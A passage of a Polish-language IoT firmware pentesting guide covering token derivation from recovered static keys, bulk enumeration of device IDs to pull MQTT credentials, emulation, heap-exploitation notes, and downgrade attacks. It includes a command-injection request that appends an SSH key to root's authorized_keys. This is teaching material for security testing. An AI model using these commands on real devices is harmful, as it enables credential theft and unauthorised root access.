- Podłącz adapter UART 3,3 V (TX/RX/GND) i przechwyć dzienniki:

```bash
picocom -b 115200 /dev/ttyUSB0
```

- Poszukaj wierszy zawierających wzorzec adresu URL konfiguracji chmurowej i adres brokera, na przykład:

```
Online Config URL https://api.vendor.tld/pf/<deviceId>/<token>
MQTT: mqtt://mq-gw.vendor.tld:8001
```

2) Odzyskanie STATIC_KEY i algorytmu tokenu z oprogramowania układowego

- Wczytaj pliki binarne do Ghidry/radare2 i wyszukaj ścieżkę konfiguracji ("/pf/") lub użycie MD5.
- Potwierdź algorytm (np. MD5(deviceId||STATIC_KEY)).
- Wyprowadź token w Bashu i zamień skrót na wielkie litery:

```bash
DEVICE_ID="d88b00112233"
STATIC_KEY="cf50deadbeefcafebabe"
printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}'
```

3) Pozyskiwanie konfiguracji chmurowej i danych logowania MQTT

- Złóż adres URL i pobierz JSON za pomocą curl; użyj jq, aby wyodrębnić sekrety:

```bash
API_HOST="https://api.vendor.tld"
TOKEN=$(printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}')
curl -sS "$API_HOST/pf/${DEVICE_ID}/${TOKEN}" | jq .
# Fields often include: mqtt host/port, clientId, username, password, topic prefix (tpkfix)
```

4) Wykorzystanie jawnego MQTT i słabych list kontroli dostępu do tematów (jeśli występują)

- Użyj odzyskanych poświadczeń, aby subskrybować tematy konserwacyjne i wyszukiwać poufne zdarzenia:

```bash
mosquitto_sub -h <broker> -p <port> -V mqttv311 \
  -i <client_id> -u <username> -P <password> \
  -t "<topic_prefix>/<deviceId>/admin" -v
```

5) Wyliczanie przewidywalnych identyfikatorów urządzeń (na dużą skalę, za zgodą)

- Wiele ekosystemów umieszcza bajty OUI producenta, produktu i typu, po których następuje sekwencyjny sufiks.
- Możesz iterować po potencjalnych identyfikatorach, wyprowadzać tokeny i programowo pobierać konfiguracje:

```bash
API_HOST="https://api.vendor.tld"; STATIC_KEY="cf50deadbeef"; PREFIX="d88b1603" # OUI+type
for SUF in $(seq -w 000000 0000FF); do
  DEVICE_ID="${PREFIX}${SUF}"
  TOKEN=$(printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}')
  curl -fsS "$API_HOST/pf/${DEVICE_ID}/${TOKEN}" | jq -r '.mqtt.username,.mqtt.password' | sed "/null/d" && echo "$DEVICE_ID"
done
```

Uwagi
- Zawsze uzyskaj wyraźną zgodę przed podjęciem próby masowego wyliczania.
- W miarę możliwości preferuj emulację lub analizę statyczną w celu odzyskania sekretów bez modyfikowania sprzętu docelowego.


Proces emulacji oprogramowania układowego umożliwia **analizę dynamiczną** działania urządzenia lub pojedynczego programu. Takie podejście może wiązać się z problemami wynikającymi z zależności od sprzętu lub architektury, ale przeniesienie głównego systemu plików albo określonych plików binarnych na urządzenie o zgodnej architekturze i kolejności bajtów, takie jak Raspberry Pi, lub na gotową maszynę wirtualną może ułatwić dalsze testowanie.

### <span class="translation-source-anchor" id="emulating-individual-binaries"></span>Emulowanie pojedynczych plików binarnych

W przypadku badania pojedynczych programów kluczowe jest określenie ich kolejności bajtów i architektury procesora.

#### <span class="translation-source-anchor" id="example-with-mips-architecture"></span>Przykład dla architektury MIPS

Do emulacji pliku binarnego dla architektury MIPS można użyć polecenia:

```bash
file ./squashfs-root/bin/busybox
```

Aby zainstalować niezbędne narzędzia emulacyjne:

```bash
sudo apt-get install qemu qemu-user qemu-user-static qemu-system-arm qemu-system-mips qemu-system-x86 qemu-utils
```

W przypadku MIPS (big-endian) używa się `qemu-mips`, a dla plików binarnych little-endian należy wybrać `qemu-mipsel`.

#### <span class="translation-source-anchor" id="arm-architecture-emulation"></span>Emulacja architektury ARM

W przypadku plików binarnych ARM proces jest podobny — do emulacji używa się emulatora `qemu-arm`.

### <span class="translation-source-anchor" id="full-system-emulation"></span>Emulacja całego systemu

Narzędzia takie jak [Firmadyne](https://github.com/firmadyne/firmadyne), [Firmware Analysis Toolkit](https://github.com/attify/firmware-analysis-toolkit) i inne ułatwiają emulację całego oprogramowania układowego, automatyzując ten proces i wspomagając analizę dynamiczną.

### <span class="translation-source-anchor" id="reconstructing-split-and-verified-root-filesystems-for-emulation"></span>Odtwarzanie podzielonych i zweryfikowanych głównych systemów plików na potrzeby emulacji

Jeśli superblok SquashFS jest czytelny, ale przesunięcia i-węzłów, katalogów lub tabeli fragmentów są niemożliwe, nie poprawiaj od razu `unsquashfs`. Przeanalizuj wstecznie wczesny plik binarny rozruchu i odtwórz tworzony przez niego graf urządzeń blokowych: systemy wbudowane mogą udostępniać nominalną partycję główną, ale tworzyć rzeczywisty system plików za pomocą mapowania `dm-linear`, które dołącza sektory pożyczone z innej partycji. Kontrole obejmujące wyłącznie superblok mogą zakończyć się powodzeniem, nawet jeśli wszystkie późniejsze bloki metadanych są przesunięte.<sup>[[11]](#references)</sup>

Zachowaj dokładnie arytmetykę używaną przez firmware. W szczególności ustal, czy długości są wyrażone w bajtach, sektorach po 512 bajtów czy stronach po 4 KiB; zachowaj pierwotną kolejność przesunięć i obcinania oraz uwzględnij zależne od banku obszary końcowe w układach A/B. Na przykład `(partition_bytes >> 12) << 3` najpierw obcina wynik do granicy 4 KiB, a dopiero potem wyraża go w sektorach po 512 bajtów; zastąpienie go przez `partition_bytes // 512` może przesunąć dołączany obszar o kilka kilobajtów i uszkodzić wszystkie dalsze tabele SquashFS.<sup>[[11]](#references)</sup>

Przydatna procedura walidacji:<sup>[[11]](#references)</sup>

1. Odtwórz z pliku binarnego weryfikatora/init każde źródłowe urządzenie, sektor początkowy i długość segmentu `dm-linear`.
2. Połącz zakresy lub odwzoruj je, nie zmieniając zasad wyrównania.
3. Jeśli ekstrakcja nadal się nie powiedzie, przeszukaj jedynie niewielki obszar wokół przewidywanej granicy i wymagaj kilku kolejnych prawidłowych struktur metadanych, zamiast uznawać za wystarczający sam wiarygodnie wyglądający superblok.
4. Uruchom niezmodyfikowany `unsquashfs` na odtworzonym obrazie; poprawne przejście przez wszystkie katalogi i fragmenty jest mocniejszym dowodem niż `unsquashfs -stat`.

#### <span class="translation-source-anchor" id="analyst-controlled-dm-verity-replacement"></span>Kontrolowana przez analityka podmiana dm-verity

Gdy analityk kontroluje jądro QEMU, initramfs i dyski wirtualne, zmodyfikowany system główny można uruchomić, zastępując weryfikacyjny proces PID 1 dostawcy niewielkim statycznie linkowanym programem init. To **podmiana łańcucha rozruchowego w środowisku laboratoryjnym**, a nie złamanie dm-verity, jego podpisu RSA, Secure Boot ani klucza zabezpieczonego przez TPM.<sup>[[11]](#references)</sup>

Zastępczy init powinien odzwierciedlać operacyjne elementy pierwotnej ścieżki rozruchu: zamontować `devtmpfs`, wywołać `setsid()`, podłączyć `/dev/console` do deskryptorów plików 0–2, zamontować `/proc` i `/sys`, poczekać na udostępnione urządzenie blokowe, zamontować zmodyfikowany system główny tylko do odczytu, odłączyć pseud systemy plików starego katalogu głównego, przenieść nowe montowanie do `/`, wykonać `chroot` i uruchomić `execve()` z oryginalnym plikiem `/sbin/init` firmware'u. Odłączenie `/dev`, `/proc` i `/sys` **przed** `MS_MOVE` zapobiega przypadkowemu odłączeniu punktów montowania należących do nowego systemu głównego.<sup>[[11]](#references)</sup>

Oddziel zmienny stan urządzenia od zmodyfikowanego, niezmiennego systemu głównego. Nakładka qcow2 może zachować stan LVM oryginalnego dysku, a drugi dysk virtio tylko do odczytu może udostępniać zmodyfikowany system SquashFS:<sup>[[11]](#references)</sup>

```bash
qemu-img create -f qcow2 -F raw -b emmc.raw overlay.qcow2
qemu-system-x86_64 ... -kernel bzImage -initrd custom-initramfs.cpio.gz \
  -drive if=none,id=emmc,format=qcow2,file=overlay.qcow2 \
  -device sdhci-pci -device sd-card,drive=emmc \
  -drive if=virtio,format=raw,readonly=on,file=rootfs-edited.squashfs
```

#### <span class="translation-source-anchor" id="offline-image-state-debugging"></span>Debugowanie stanu obrazu poza systemem

Sprawdzaj stan trwały poza maszyną wirtualną, gdy powolne uruchamianie, destrukcyjne skrypty startowe lub zawodny zapis konsoli utrudniają ustalenie przyczyny awarii. Nigdy nie podłączaj nakładki używanej przez działającą maszynę wirtualną; udostępnij ją za pomocą `qemu-nbd`, ogranicz wykrywanie LVM do zamierzonej partycji NBD i dezaktywuj grupę woluminów przed jej odłączeniem.<sup>[[11]](#references)</sup>

```bash
sudo modprobe nbd max_part=16
sudo qemu-nbd --connect=/dev/nbd0 overlay.qcow2
sudo vgscan --config 'devices { filter = ["a|/dev/nbd0p4|", "r|.*|"] }'
# inspect/fsck/mount the discovered logical volumes
sudo vgchange -an VG_NAME
sudo qemu-nbd --disconnect /dev/nbd0
```

Aby można było powtarzalnie izolować usterki, zapisuj pliki znaczników z datą i godziną na stabilnym, zapisywalnym woluminie i weryfikuj je poza systemem; `/dev/kmsg`, potoki FIFO i nietrwałe konsole mogą dawać fałszywie ujemne wyniki z powodu ograniczania częstotliwości lub przedwczesnego zakończenia procesu. Przed zmianą niezwiązanego kodu porównaj też dokładne interfejsy między warstwami: `uname -r` z `/lib/modules/`, funkcje ext4 na dysku z konfiguracją jądra oraz generację Mesa `libGL` z ABI sterownika DRI i nazwami sterowników wywnioskowanymi z PCI. Komponent może istnieć, a nawet zostać pomyślnie załadowany przez `dlopen()`, a mimo to pozostać bezużyteczny, ponieważ korzystający z niego element oczekuje innego ABI.<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="dynamic-analysis-in-practice"></span>Analiza dynamiczna w praktyce

Na tym etapie do analizy wykorzystuje się rzeczywiste lub emulowane środowisko urządzenia. Niezbędne jest zachowanie dostępu do powłoki systemu operacyjnego i systemu plików. Emulacja może nie odwzorowywać idealnie interakcji sprzętowych, co czasami wymaga ponownego uruchomienia emulacji. Analiza powinna ponownie objąć system plików, wykorzystać dostępne strony internetowe i usługi sieciowe oraz zbadać podatności programu rozruchowego. Testy integralności oprogramowania układowego mają kluczowe znaczenie dla wykrywania potencjalnych podatności związanych z tylnymi furtkami.

## <span class="translation-source-anchor" id="runtime-analysis-techniques"></span>Techniki analizy w czasie działania

Analiza w czasie działania polega na interakcji z procesem lub plikiem binarnym w jego środowisku operacyjnym. Wykorzystuje się do tego narzędzia takie jak gdb-multiarch, Frida i Ghidra, aby ustawiać punkty przerwania i identyfikować podatności za pomocą fuzzingu oraz innych technik.

W przypadku celów wbudowanych bez pełnego debugera **skopiuj na urządzenie statycznie połączony program `gdbserver`** i podłącz się zdalnie:<sup>[[6]](#references)</sup>

```bash
# On device
gdbserver :1234 /usr/bin/targetd
```

```bash
# On host
gdb-multiarch /path/to/targetd
target remote <device-ip>:1234
```

### <span class="translation-source-anchor" id="zigbee--radio-co-processor-message-mapping"></span>Mapowanie komunikatów Zigbee / koprocesora radiowego

W koncentratorach IoT stos radiowy jest często podzielony między **radiowy mikrokontroler** a proces działający w przestrzeni użytkownika systemu Linux. Przydatny przebieg pracy polega na prześledzeniu ścieżki:<sup>[[8]](#references)</sup>

1. **ramka RF** przesyłana drogą radiową
2. **parser po stronie kontrolera** w radiowym mikrokontrolerze
3. **tekstowy protokół szeregowy/UART lub TLV** przekazywany do systemu Linux (na przykład `/dev/tty*`)
4. **dyspozytor aplikacji** w głównym demonie
5. **program obsługi specyficzny dla protokołu / maszyna stanów**

Taka architektura tworzy dwa cele analizy wstecznej zamiast jednego. Jeśli kontroler przekształca binarne ramki radiowe w protokół tekstowy, taki jak `Group,Command,arg1,arg2,...`, ustal:

- **grupy komunikatów** i tabele dyspozycji
- Które komunikaty mogą pochodzić z **sieci** , a które od samego kontrolera
- Dokładne **pola rozróżniające specyficzne dla producenta** (na przykład Zigbee `manufacturer_code` i niestandardowe `cluster_command`)
- Które programy obsługi są dostępne wyłącznie podczas **dołączania urządzenia do sieci**, wykrywania lub pobierania oprogramowania układowego/modelu

W przypadku Zigbee przechwyć ruch podczas parowania i sprawdź, czy urządzenie nadal używa domyślnego **klucza łącza** `ZigBeeAlliance09`. Jeśli tak, podsłuchanie ruchu podczas dołączania urządzenia do sieci może ujawnić **klucz sieciowy**. Kody instalacyjne w Zigbee 3.0 ograniczają to zagrożenie, dlatego odnotuj, czy testowane urządzenie rzeczywiście wymusza ich użycie.

### <span class="translation-source-anchor" id="manufacturer-specific-protocol-handlers-and-fsm-gated-reachability"></span>Specyficzne dla producenta programy obsługi protokołu i dostępność zależna od FSM

Niestandardowe polecenia Zigbee/ZCL są często lepszym celem niż standaryzowane klastry, ponieważ trafiają do **niestandardowego kodu parsującego** i wewnętrznych **maszyn stanów FSM** , których walidacja jest mniej sprawdzona.<sup>[[8]](#references)</sup>

Praktyczny przepływ pracy:

- Przeanalizuj wstecz dyspozytor poleceń, aż znajdziesz **program obsługi dostępny wyłącznie u producenta**.
- Odtwórz tabele **stanów FSM**, **zdarzeń**, **warunków**, **działań** i **następnych stanów** .
- Zidentyfikuj **stany przejściowe** , które automatycznie przechodzą dalej, oraz gałęzie ponawiania prób/błędów, które ostatecznie resetują lub zwalniają stan kontrolowany przez atakującego.
- Potwierdź, które prawidłowe wymiany protokołu są wymagane, aby umieścić demona w podatnym stanie, zamiast zakładać, że do wadliwego procedury obsługi zawsze można uzyskać dostęp.

W przypadku protokołów wrażliwych na opóźnienia odtwarzanie pakietów za pomocą frameworka Python może być zbyt wolne. Bardziej niezawodnym podejściem jest emulowanie prawidłowego urządzenia na rzeczywistym sprzęcie (na przykład **nRF52840**) przy użyciu stosu klasy dostawcy, aby udostępnić właściwe **punkty końcowe**, **atrybuty** oraz harmonogram parowania.

### <span class="translation-source-anchor" id="fragmented-download-bug-class-in-embedded-daemons"></span>Klasa błędów związanych z fragmentowanym pobieraniem w osadzonych demonach

Powtarzająca się klasa błędów oprogramowania układowego występuje przy **fragmentowanym pobieraniu blobów/modeli/konfiguracji**:<sup>[[8]](#references)</sup>

1. **Pierwszy fragment** (`offset == 0`) zapisuje `ctx->total_size` i alokuje `malloc(total_size)`.
2. Kolejne fragmenty weryfikują wyłącznie kontrolowane przez atakującego pola **lokalne dla pakietu** , takie jak `packet_total_size >= offset + chunk_len`.
3. Kopiowanie używa `memcpy(&ctx->buffer[offset], chunk, chunk_len)` bez sprawdzania względem **pierwotnego rozmiaru alokacji**.

Pozwala to atakującemu wysłać:

- Pierwszy prawidłowy fragment z zadeklarowanym **małym** rozmiarem całkowitym, aby wymusić małą alokację na stercie.
- Późniejszy fragment z **oczekiwanym przesunięciem** , ale większym `chunk_len`.
- Sfałszowany rozmiar lokalny dla pakietu, który przechodzi świeżo wykonywane kontrole, a mimo to powoduje przepełnienie pierwotnie zaalokowanego bufora.

Gdy podatna ścieżka znajduje się za logiką parowania, wykorzystanie luki musi obejmować wystarczający poziom **emulacji urządzenia** , by doprowadzić cel do oczekiwanego stanu pobierania modelu lub bloba przed wysłaniem nieprawidłowych fragmentów.

### <span class="translation-source-anchor" id="protocol-driven-free-triggers"></span>Wywołania `free()` sterowane protokołem

W osadzonych demonach najprostszym sposobem wywołania wykorzystania metadanych sterty często nie jest „czekanie na czyszczenie”, lecz **wymuszenie obsługi błędów przez sam protokół**:<sup>[[8]](#references)</sup>

- Wysyłaj nieprawidłowe kolejne fragmenty, aby wprowadzić maszynę stanów FSM w stan **ponawiania próby** lub **błędu** .
- Przekrocz próg ponawiania prób, aby demon **zresetował kontekst** i zwolnił uszkodzony bufor.
- Wykorzystaj to przewidywalne wywołanie `free()`, aby uruchomić mechanizmy alokatora, zanim proces ulegnie awarii z innych przyczyn.

Jest to szczególnie przydatne w przypadku alokatorów typu **musl/uClibc/dlmalloc** w osadzonym systemie Linux, gdzie uszkodzenie metadanych fragmentów może zmienić logikę unlink/unbin w prymityw zapisu. Stabilny schemat polega na uszkodzeniu **pola rozmiaru** , aby przekierować przeglądanie alokatora do **fałszywych fragmentów umieszczonych w przepełnionym buforze**, zamiast od razu nadpisywać rzeczywiste wskaźniki koszy i powodować awarię procesu.

## <span class="translation-source-anchor" id="binary-exploitation-and-proof-of-concept"></span>Eksploatacja binarna i dowód koncepcji

Opracowanie PoC dla zidentyfikowanych luk wymaga dogłębnego zrozumienia architektury celu oraz programowania w językach niskiego poziomu. Ochrona środowiska wykonawczego binariów w systemach wbudowanych jest rzadkością, ale gdy występuje, mogą być konieczne techniki takie jak programowanie zorientowane na powrót (ROP).

### <span class="translation-source-anchor" id="uclibc-fastbin-exploitation-notes-embedded-linux"></span>Uwagi dotyczące eksploatacji fastbin w uClibc (osadzony system Linux)

- **Fastbiny i konsolidacja:** uClibc używa fastbinów podobnych do tych w glibc. Późniejsza duża alokacja może wywołać `__malloc_consolidate()`, dlatego każdy fałszywy fragment musi przejść kontrole (rozsądny rozmiar, `fd = 0` i sąsiednie fragmenty rozpoznawane jako „zajęte”).<sup>[[6]](#references)</sup>
- **Binarne pliki niewykonywalne niezależnie od położenia (non-PIE) przy ASLR:** jeśli ASLR jest włączony, ale główny plik binarny jest **non-PIE**, adresy `.data/.bss` w obrębie pliku są stabilne. Można wskazać obszar, który już przypomina prawidłowy nagłówek fragmentu sterty, aby skierować alokację fastbin na **tablicę wskaźników do funkcji**.
- **Znak NUL zatrzymujący parser:** podczas parsowania JSON znak `\x00` w ładunku może zatrzymać parsowanie, pozostawiając końcowe bajty kontrolowane przez atakującego do wykonania pivotu stosu/łańcucha ROP.
- **Shellcode za pośrednictwem `/proc/self/mem`:** łańcuch ROP wywołujący `open("/proc/self/mem")`, `lseek()` i `write()` może umieścić wykonywalny shellcode w znanym mapowaniu pamięci i przekazać do niego wykonanie.

## <span class="translation-source-anchor" id="prepared-operating-systems-for-firmware-analysis"></span>Przygotowane systemy operacyjne do analizy oprogramowania układowego

Systemy operacyjne takie jak [AttifyOS](https://github.com/adi0x90/attifyos) i [EmbedOS](https://github.com/scriptingxss/EmbedOS) zapewniają wstępnie skonfigurowane środowiska do testowania bezpieczeństwa oprogramowania układowego, wyposażone w niezbędne narzędzia.

## <span class="translation-source-anchor" id="prepared-oss-to-analyze-firmware"></span>Przygotowane systemy operacyjne do analizy oprogramowania układowego

- [**AttifyOS**](https://github.com/adi0x90/attifyos): AttifyOS to dystrybucja przeznaczona do przeprowadzania oceny bezpieczeństwa i testów penetracyjnych urządzeń Internetu rzeczy (IoT). Oszczędza wiele czasu, zapewniając wstępnie skonfigurowane środowisko z załadowanymi wszystkimi niezbędnymi narzędziami.
- [**EmbedOS**](https://github.com/scriptingxss/EmbedOS): system operacyjny do testowania bezpieczeństwa urządzeń wbudowanych, oparty na Ubuntu 18.04 i wyposażony w narzędzia do testowania bezpieczeństwa oprogramowania układowego.

## <span class="translation-source-anchor" id="firmware-downgrade-attacks--insecure-update-mechanisms"></span>Ataki polegające na obniżeniu wersji oprogramowania układowego i niezabezpieczone mechanizmy aktualizacji

Nawet jeśli producent weryfikuje podpisy kryptograficzne obrazów oprogramowania układowego, **często pomija ochronę przed przywróceniem starszej wersji (downgrade)**. Jeśli program rozruchowy lub program ładujący trybu odzyskiwania weryfikuje jedynie podpis za pomocą osadzonego klucza publicznego, ale nie porównuje *wersji* (ani licznika monotonicznego) wgrywanego obrazu, atakujący może legalnie zainstalować **starsze, podatne oprogramowanie układowe z nadal prawidłowym podpisem** , ponownie wprowadzając tym samym załatane luki.<sup>[[4]](#references)</sup>

Typowy przebieg ataku:

1. **Pozyskaj starszy, podpisany obraz**
   * Pobierz go z publicznego portalu pobierania producenta, sieci CDN lub strony pomocy technicznej.
   * Wyodrębnij go z towarzyszących aplikacji mobilnych lub desktopowych (np. z katalogu `assets/firmware/` w pliku APK na Androida).
   * Pobierz go z repozytoriów zewnętrznych, takich jak VirusTotal, archiwa internetowe, fora itp.
2. **Prześlij obraz do urządzenia lub udostępnij go urządzeniu** za pośrednictwem dowolnego dostępnego kanału aktualizacji:
   * Interfejs WWW, API aplikacji mobilnej, USB, TFTP, MQTT itp.
   * Wiele konsumenckich urządzeń IoT udostępnia *nieuwierzytelnione* punkty końcowe HTTP(S), które przyjmują zakodowane w Base64 obrazy oprogramowania układowego, dekodują je po stronie serwera i uruchamiają procedurę odzyskiwania lub aktualizacji.
3. Po obniżeniu wersji wykorzystaj lukę, która została załatana w nowszym wydaniu (na przykład filtr zapobiegający wstrzykiwaniu poleceń, dodany w późniejszej wersji).
4. Opcjonalnie ponownie wgraj najnowszy obraz lub wyłącz aktualizacje, aby uniknąć wykrycia po uzyskaniu trwałego dostępu.

### <span class="translation-source-anchor" id="example-command-injection-after-downgrade"></span>Przykład: wstrzyknięcie poleceń po obniżeniu wersji

```http
POST /check_image_and_trigger_recovery?md5=1; echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC...' >> /root/.ssh/authorized_keys HTTP/1.1
Host: 192.168.0.1
Content-Type: application/octet-stream
Content-Length: 0
```

W podatnym (starszym) oprogramowaniu układowym parametr `md5` jest bezpośrednio doklejany do polecenia powłoki bez oczyszczania, co umożliwia wstrzykiwanie dowolnych poleceń (w tym przypadku — włączenie dostępu roota za pomocą klucza SSH). Nowsze wersje oprogramowania układowego wprowadziły podstawowy filtr znaków, ale brak ochrony przed przywróceniem starszej wersji sprawia, że poprawka jest nieskuteczna.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="extracting-firmware-from-mobile-apps"></span>Wyodrębnianie oprogramowania układowego z aplikacji mobilnych

Wielu producentów dołącza pełne obrazy oprogramowania układowego do swoich aplikacji mobilnych, aby aplikacja mogła aktualizować urządzenie przez Bluetooth/Wi-Fi. Pakiety te są zwykle przechowywane w postaci niezaszyfrowanej w pliku APK/APEX, w ścieżkach takich jak `assets/fw/` lub `res/raw/`. Narzędzia takie jak `apktool`, `ghidra` czy nawet zwykły `unzip` umożliwiają wyodrębnienie podpisanych obrazów bez dostępu do fizycznego sprzętu.<sup>[[4]](#references)</sup>

```
$ apktool d vendor-app.apk -o vendor-app
$ ls vendor-app/assets/firmware
firmware_v1.3.11.490_signed.bin
```

### <span class="translation-source-anchor" id="updater-only-anti-rollback-bypass-in-ab-slot-designs"></span>Obejście zabezpieczenia przed przywróceniem starszej wersji wyłącznie w module aktualizującym w konstrukcjach z partycjami A/B

Niektórzy producenci wdrażają mechanizm **zapadkowy** chroniący przed obniżeniem wersji, ale tylko w logice *modułu aktualizującego* (na przykład w procedurze UDS przez CAN, poleceniu trybu odzyskiwania lub agencie OTA działającym w przestrzeni użytkownika). Jeśli **program rozruchowy** sprawdza później tylko podpis/CRC obrazu i ufa tabeli partycji lub metadanym gniazda, ochronę przed przywróceniem starszej wersji nadal można obejść.<sup>[[7]](#references)</sup>

Typowa słaba konstrukcja:

- Metadane oprogramowania układowego zawierają zarówno deskryptor wersji, jak i **zapadkę bezpieczeństwa** / licznik monotoniczny.
- Moduł aktualizujący porównuje wartość zapadki obrazu z wartością zapisaną w pamięci trwałej i odrzuca starsze podpisane obrazy.
- Program rozruchowy **nie** analizuje tej zapadki, a przed uruchomieniem wybranego gniazda weryfikuje jedynie nagłówek, CRC i podpis.
- Aktywacja gniazda jest zapisywana oddzielnie w tabeli partycji lub liczniku generacji dla danego gniazda i **nie jest kryptograficznie powiązana** z dokładnym skrótem zweryfikowanego oprogramowania układowego.

W systemach z dwoma gniazdami umożliwia to operację typu **zweryfikuj jeden obraz / uruchom inny obraz** . Jeśli atakujący może sprawić, że moduł aktualizujący oznaczy gniazdo B jako cel następnego rozruchu przy użyciu aktualnego, podpisanego obrazu, a później nadpisać gniazdo B przed ponownym uruchomieniem, program rozruchowy może mimo to uruchomić starszy obraz, ponieważ ufa wyłącznie wcześniej zatwierdzonym metadanym gniazda.

Typowy schemat nadużycia:

1. Prześlij **aktualne, podpisane** oprogramowanie układowe do nieaktywnego gniazda i uruchom standardową procedurę weryfikacji/przełączania, aby oznaczyć to gniazdo jako następne aktywne.
2. **Jeszcze nie uruchamiaj ponownie**. W tej samej sesji ponownie uruchom procedurę przygotowania/kasowania gniazda.
3. Wykorzystaj nieaktualny stan rozruchu lub nieaktualną logikę wyboru gniazda, aby moduł aktualizujący skasował **to samo fizyczne gniazdo** , które właśnie zostało aktywowane.
4. Zapisz w tym gnieździe **starsze, ale nadal podpisane** oprogramowanie układowe.
5. Pomiń procedurę weryfikacji, która wymusza przestrzeganie zapadki, i uruchom ponownie urządzenie bezpośrednio.
6. Program rozruchowy wybiera aktywowane gniazdo, sprawdza tylko podpis/integralność i uruchamia stary obraz.

Na co zwrócić uwagę podczas analizy wstecznej implementacji aktualizacji A/B:

- Wybór gniazda oparty na **flagach rozruchowych** , które nie są odświeżane po pomyślnym przełączeniu.
- Procedura w stylu `prepare_passive_slot()`, która kasuje slot na podstawie nieaktualnego stanu zamiast **obecnego zatwierdzonego układu**.
- Funkcja w stylu `part_write_layout()`, która jedynie zwiększa **licznik generacji** / ustawia flagę aktywności, ale nie zapisuje zweryfikowanego skrótu obrazu.
- Kontrole mechanizmu ratchet zaimplementowane w przestrzeni użytkownika lub kodzie aktualizatora, ale **nie** w pamięci ROM / programie rozruchowym / etapach bezpiecznego rozruchu.
- Procedury kasowania lub odzyskiwania, które pozostawiają slot oznaczony jako możliwy do uruchomienia, nawet po usunięciu i ponownym zapisaniu jego zawartości.

### <span class="translation-source-anchor" id="checklist-for-assessing-update-logic"></span>Lista kontrolna oceny logiki aktualizacji

* Czy transport i uwierzytelnianie *punktu końcowego aktualizacji* są odpowiednio zabezpieczone (TLS + uwierzytelnianie)?
* Czy przed wgraniem urządzenie porównuje **numery wersji** lub **monotoniczny licznik zapobiegający przywracaniu starszej wersji** ?
* Czy obraz jest weryfikowany w ramach łańcucha bezpiecznego rozruchu (np. podpisy są sprawdzane przez kod ROM-u)?
* Czy **program rozruchowy egzekwuje ten sam mechanizm ratchetingu** co aktualizator, zamiast sprawdzać tylko podpis/sumę CRC?
* Czy metadane aktywacji slotu są **powiązane ze zweryfikowanym skrótem/wersją oprogramowania układowego**, czy też slot można zmodyfikować po jego aktywowaniu?
* Czy po pomyślnym przełączeniu slotu urządzenie jest zmuszane do ponownego uruchomienia, czy też w tej samej sesji nadal można uruchomić późniejsze procedury aktualizacji/kasowania?
* Czy kod przestrzeni użytkownika wykonuje dodatkowe kontrole poprawności (np. dozwolonej mapy partycji, numeru modelu)?
* Czy przepływy aktualizacji *częściowych* lub *z kopii zapasowej* korzystają z tej samej logiki walidacji?

> 💡  Jeśli brakuje któregokolwiek z powyższych elementów, platforma jest prawdopodobnie podatna na ataki polegające na przywracaniu starszej wersji.

## <span class="translation-source-anchor" id="vulnerable-firmware-to-practice"></span>Podatne oprogramowanie układowe do ćwiczeń

Aby poćwiczyć wykrywanie luk w oprogramowaniu układowym, zacznij od poniższych projektów z podatnym oprogramowaniem układowym.

- OWASP IoTGoat
  - [https://github.com/OWASP/IoTGoat](https://github.com/OWASP/IoTGoat)
- Projekt Damn Vulnerable Router Firmware
  - [https://github.com/praetorian-code/DVRF](https://github.com/praetorian-code/DVRF)
- Cholernie podatny router ARM (DVAR)
  - [https://blog.exploitlab.net/2018/01/dvar-damn-vulnerable-arm-router.html](https://blog.exploitlab.net/2018/01/dvar-damn-vulnerable-arm-router.html)
- ARM-X
  - [https://github.com/therealsaumil/armx#downloads](https://github.com/therealsaumil/armx#downloads)
- Maszyna wirtualna Azeria Labs 2.0
  - [https://azeria-labs.com/lab-vm-2-0/](https://azeria-labs.com/lab-vm-2-0/)
- Diabelnie podatne urządzenie IoT (DVID)
  - [https://github.com/Vulcainreo/DVID](https://github.com/Vulcainreo/DVID)

### <span class="translation-source-anchor" id="compare-a-vulnerable-iot-image-with-its-corrected-twin"></span>Porównaj podatny obraz IoT z jego poprawionym odpowiednikiem

[IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench) udostępnia syntetyczne obrazy Yocto `qemuarm64`, z jednym profilem urządzenia i jedną podatnością na obraz, a także poprawione odpowiedniki do porównania.<sup>[[16]](#references)</sup> Są to obrazy laboratoryjne, **nie oprogramowanie sprzętowe producenta**: w niektórych przypadkach opartych na łączności radiowej ramki aplikacyjne są przesyłane przez MQTT lub TCP zamiast emulowania łączności radiowej.<sup>[[17]](#references)</sup> Uruchamiaj je wyłącznie w odizolowanym, jednorazowym środowisku; nie udostępniaj przekierowanych portów niezaufanym sieciom.<sup>[[16]](#references)</sup>

Aby przeprowadzić test regresyjny exploita, zbuduj jeden obraz i jego bliźniaczy wariant `-fixed`, uruchom je **pojedynczo**, i wyślij do każdego te same dane wejściowe.<sup>[[17]](#references)[[18]](#references)</sup> Bliźniaczy wariant naprawiony zachowuje urządzenie i usługę, ale usuwa wskazaną podatność.<sup>[[18]](#references)</sup> `--only-fixed` wybiera wyłącznie poprawione obrazy, a `--firmware` ogranicza kompilację do dokładnego identyfikatora.<sup>[[19]](#references)</sup> Docker Compose buduje obraz Yocto; do uruchomienia na hoście potrzebne są QEMU i `zstd` albo `scripts/run-qemu-docker.sh` na hoście z systemem Linux i Dockerem.<sup>[[16]](#references)</sup>

Na przykład, z katalogu głównego repozytorium benchmarku porównaj przypadek [wstrzyknięcia polecenia](../../pentesting-web/command-injection.md) w usłudze MQTT inteligentnego gniazdka.<sup>[[17]](#references)</sup> Uruchom podatny obraz w jednym terminalu, następnie uruchom klienta w drugim; zatrzymaj QEMU przed uruchomieniem naprawionego obrazu i powtórz to samo żądanie klienta.<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup> Klient korzysta z przekierowanego na hoście portu MQTT `1883`; odpowiedź podatnego obrazu zawiera `uid=0(root)`, natomiast naprawiony obraz nie powinien wykonać wstrzykniętego polecenia `id`.<sup>[[17]](#references)[[18]](#references)</sup> Sprawdza to sygnał exploita, a nie tylko statyczne ustalenie.

```bash
